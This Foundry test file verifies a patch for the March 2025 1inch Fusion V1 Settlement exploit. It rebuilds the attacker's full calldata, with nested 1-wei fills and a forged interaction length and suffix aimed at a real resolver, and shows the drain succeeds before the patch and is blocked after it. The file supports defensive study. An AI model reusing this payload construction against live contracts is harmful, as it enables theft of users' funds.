// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import "forge-std/Test.sol";

// Patch verification for the 1inch Fusion V1 Settlement exploit (March 2025).
//
// The fix (patch/fix.diff): Settlement._settleOrder() reverts with IncorrectCalldataParams()
// unless the interaction's length word and bytes lie inside `data`. A huge
// interactionLength (0xfff...fe00 = -512) can then no longer wrap
// add(interactionLength, suffixLength) to 0 or move the suffix-write offset backwards.
// The patched runtime in patch/runtime/<address>.hex is the patched source (patch/src/...)
// compiled with the on-chain contract's exact compiler settings, immutables carried over;
// it is built by crypto-training's scripts/build-poc-patch.mjs and is the same code the
// EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2025-03-OneInchFusionV1SettlementHack.sol_exp --match-path test/OneInchFusionV1SettlementHack.sol_patch.sol -vv

interface IERC20Like {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
}

interface ISettlementV1 {
    function settleOrders(bytes calldata data) external;
}

interface IRouterV5 {
    function hashOrder(PatchOrder calldata order) external view returns (bytes32);
}

// Limit Order Protocol V3 (AggregationRouterV5) order, as in the PoC test.
struct PatchOrder {
    uint256 salt;
    address makerAsset;
    address takerAsset;
    address maker;
    address receiver;
    address allowedSender;
    uint256 makingAmount;
    uint256 takingAmount;
    uint256 offsets;
    bytes interactions;
}

address constant ATTACK_DEPLOYER = 0xA7264a43A57Ca17012148c46AdBc15a5F951766e;
address constant ATTACK_CONTRACT = 0x019BfC71D43c3492926D4A9a6C781F36706970C9;
address constant VICTIM = 0xB02F39e382c90160Eb816DE5e0E428ac771d77B5; // TrustedVolumes resolver
address constant FUNDS_RECEIVER = 0xBbb587E59251D219a7a05Ce989ec1969C01522C0;
address constant SETTLEMENT = 0xA88800CD213dA5Ae406ce248380802BD53b47647;
address constant ROUTER_V5 = 0x1111111254EEB25477B68fb85Ed929f73A960582;
address constant USDC = 0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48;
address constant USDT = 0xdAC17F958D2ee523a2206206994597C13D831ec7;

/// An honest Fusion resolver: starts a settlement and, in the final interaction, pays the
/// taker amount that Settlement asks for (the last (token, amount) pair of tokensAndAmounts).
contract HonestResolver {
    function settle(bytes calldata data) external {
        ISettlementV1(SETTLEMENT).settleOrders(data);
    }

    function resolveOrders(address resolver, bytes calldata tokensAndAmounts, bytes calldata) external {
        require(msg.sender == SETTLEMENT && resolver == address(this), "only own settlements");
        (address token, uint256 amount) = abi.decode(tokensAndAmounts[tokensAndAmounts.length - 0x40:], (address, uint256));
        IERC20Like(token).transfer(SETTLEMENT, amount);
    }
}

contract OneInchFusionV1SettlementPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xa88800cd213da5ae406ce248380802bd53b47647.hex";
    uint256 constant AMOUNT_TO_STEAL = 0xE8D4A51000; // 1,000,000 USDC
    bytes4 constant INCORRECT_CALLDATA_PARAMS = 0x969d9818; // Settlement.IncorrectCalldataParams()

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 21982110);
        vm.label(SETTLEMENT, "Settlement");
        vm.label(ROUTER_V5, "AggregationRouterV5");
        vm.label(VICTIM, "TrustedVolumes");
    }

    function _applyPatch() internal {
        vm.etch(SETTLEMENT, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _order(uint256 salt, address receiver, uint256 takingAmount) internal pure returns (PatchOrder memory) {
        return PatchOrder(salt, USDT, USDC, ATTACK_CONTRACT, receiver, SETTLEMENT, 1, takingAmount, 0, hex"");
    }

    /// The crafted calldata of the PoC (test/OneInchFusionV1SettlementHack.sol_exp.sol), built
    /// the same way: five 1-wei "ping-pong" fills, then a sixth order whose interaction claims
    /// length 0xfff...fe00 (-512) and carries a forged dynamic suffix naming the victim.
    function _attackOrderData() internal pure returns (bytes memory) {
        uint256 FAKE_SIGNATURE_LENGTH_OFFSET = 0x240;
        uint256 FAKE_INTERACTION_LENGTH_OFFSET = 0x460;
        bytes memory zeroBytes = new bytes(FAKE_INTERACTION_LENGTH_OFFSET - FAKE_SIGNATURE_LENGTH_OFFSET);
        uint256 FAKE_INTERACTION_LENGTH = 0xfffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffe00;
        bytes memory signature = hex""; // the attacker contract accepts any signature

        bytes memory dynamicSuffix = abi.encode(0, VICTIM, USDC, 0, 0, USDC, AMOUNT_TO_STEAL, 0x40);
        bytes memory finalOrderInteraction = abi.encodePacked(SETTLEMENT, bytes1(0x01), VICTIM, new bytes(23), dynamicSuffix);
        bytes memory interaction = abi.encodePacked(
            SETTLEMENT,
            bytes1(0x00),
            abi.encode(
                _order(0, FUNDS_RECEIVER, AMOUNT_TO_STEAL),
                FAKE_SIGNATURE_LENGTH_OFFSET,
                FAKE_INTERACTION_LENGTH_OFFSET,
                0,
                AMOUNT_TO_STEAL,
                0,
                ATTACK_CONTRACT
            ),
            zeroBytes,
            FAKE_INTERACTION_LENGTH,
            finalOrderInteraction
        );
        // orders 5, 4, 3, 2 (salts 0, 1, 2, 3): 1-wei USDT fills that only grow tokensAndAmounts
        for (uint256 salt = 0; salt < 4; ++salt) {
            interaction = abi.encodePacked(
                SETTLEMENT,
                bytes1(0x00),
                abi.encode(_order(salt, ATTACK_CONTRACT, 1), signature, interaction, 0, 1, 0, ATTACK_CONTRACT)
            );
        }
        return abi.encode(_order(4, ATTACK_CONTRACT, 1), signature, interaction, 0, 1, 0, ATTACK_CONTRACT);
    }

    function _attack() internal returns (bool ok, bytes memory ret) {
        bytes memory orderData = _attackOrderData();
        vm.prank(ATTACK_DEPLOYER, ATTACK_DEPLOYER);
        (ok, ret) = ATTACK_CONTRACT.call(abi.encodeWithSignature("settle(bytes)", orderData));
    }

    /// Control: on the original Settlement the forged suffix drains the victim resolver.
    function test_vulnerable_resolverDrained() public {
        uint256 victimBefore = IERC20Like(USDC).balanceOf(VICTIM);
        uint256 receiverBefore = IERC20Like(USDC).balanceOf(FUNDS_RECEIVER);
        (bool ok,) = _attack();
        assertTrue(ok, "attack succeeds on the original code");
        uint256 stolen = IERC20Like(USDC).balanceOf(FUNDS_RECEIVER) - receiverBefore;
        emit log_named_decimal_uint("vulnerable: USDC stolen", stolen, 6);
        emit log_named_decimal_uint("vulnerable: victim USDC lost", victimBefore - IERC20Like(USDC).balanceOf(VICTIM), 6);
        assertEq(stolen, AMOUNT_TO_STEAL, "receiver gets 1,000,000 USDC");
        // the forged tokensAndAmounts holds (USDC, 1e12) and Settlement appends (USDC, 1e12) again:
        // the victim pays both entries, 1,000,000 USDC goes out and 1,000,000 stays in Settlement
        assertEq(victimBefore - IERC20Like(USDC).balanceOf(VICTIM), 2 * AMOUNT_TO_STEAL, "victim loses 2,000,000 USDC");
    }

    /// Same attack against the patched Settlement: order 6 is rejected, nothing moves.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 victimBefore = IERC20Like(USDC).balanceOf(VICTIM);
        uint256 receiverBefore = IERC20Like(USDC).balanceOf(FUNDS_RECEIVER);
        uint256 attackerUsdtBefore = IERC20Like(USDT).balanceOf(ATTACK_CONTRACT);

        (bool ok, bytes memory ret) = _attack();
        assertFalse(ok, "attack must revert");
        assertEq(ret, abi.encodeWithSelector(INCORRECT_CALLDATA_PARAMS), "reverts with IncorrectCalldataParams()");

        emit log_named_decimal_uint("patched: victim USDC", IERC20Like(USDC).balanceOf(VICTIM), 6);
        emit log_named_decimal_uint("patched: receiver USDC", IERC20Like(USDC).balanceOf(FUNDS_RECEIVER), 6);
        assertEq(IERC20Like(USDC).balanceOf(VICTIM), victimBefore, "victim keeps its USDC");
        assertEq(IERC20Like(USDC).balanceOf(FUNDS_RECEIVER), receiverBefore, "receiver gets nothing");
        assertEq(IERC20Like(USDT).balanceOf(ATTACK_CONTRACT), attackerUsdtBefore, "ping-pong fills rolled back");
    }

    uint256 constant HONEST_MAKING = 100e6; // 100 USDT
    uint256 constant HONEST_TAKING = 99e6; // 99 USDC

    /// A signed USDT -> USDC Fusion order that only `resolver` may fill, as settleOrders() input.
    function _honestSettlementData(uint256 makerKey, address maker, address resolver) internal view returns (bytes memory) {
        // Fusion order suffix (OrderSuffix.sol), read backwards from the end of interactions:
        // resolver limit (4) | resolver (20) | public time limit (4) | flags (1 resolver, no fee, no points)
        bytes memory fusionSuffix = abi.encodePacked(uint32(0), resolver, type(uint32).max, uint8(0x08));
        PatchOrder memory order =
            PatchOrder(0, USDT, USDC, maker, address(0), SETTLEMENT, HONEST_MAKING, HONEST_TAKING, 0, fusionSuffix);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(makerKey, IRouterV5(ROUTER_V5).hashOrder(order));
        // taker interaction: Settlement, FINALIZE, then the resolver to call back
        bytes memory interaction = abi.encodePacked(SETTLEMENT, bytes1(0x01), resolver);
        return abi.encode(order, abi.encodePacked(r, s, v), interaction, HONEST_MAKING, 0, HONEST_TAKING, resolver);
    }

    /// The patch keeps Fusion working: a whitelisted resolver fills a signed order end to end.
    function test_patched_honestSettlementStillWorks() public {
        _applyPatch();
        (address maker, uint256 makerKey) = makeAddrAndKey("maker");
        HonestResolver resolver = new HonestResolver();

        deal(USDT, maker, HONEST_MAKING);
        deal(USDC, address(resolver), HONEST_TAKING);
        vm.prank(maker);
        (bool approved,) = USDT.call(abi.encodeWithSignature("approve(address,uint256)", ROUTER_V5, HONEST_MAKING));
        assertTrue(approved);

        bytes memory data = _honestSettlementData(makerKey, maker, address(resolver));
        uint256 settlementUsdcBefore = IERC20Like(USDC).balanceOf(SETTLEMENT);
        resolver.settle(data);

        emit log_named_decimal_uint("patched: maker USDC received", IERC20Like(USDC).balanceOf(maker), 6);
        emit log_named_decimal_uint("patched: resolver USDT received", IERC20Like(USDT).balanceOf(address(resolver)), 6);
        assertEq(IERC20Like(USDC).balanceOf(maker), HONEST_TAKING, "maker receives 99 USDC");
        assertEq(IERC20Like(USDT).balanceOf(address(resolver)), HONEST_MAKING, "resolver receives 100 USDT");
        assertEq(IERC20Like(USDC).balanceOf(address(resolver)), 0, "resolver paid exactly the taking amount");
        assertEq(IERC20Like(USDC).balanceOf(SETTLEMENT), settlementUsdcBefore, "nothing left behind in Settlement");

        // a resolver that is not on the order's whitelist is still turned away
        HonestResolver other = new HonestResolver();
        vm.expectRevert(bytes4(keccak256("ResolverIsNotWhitelisted()")));
        other.settle(data);
    }
}
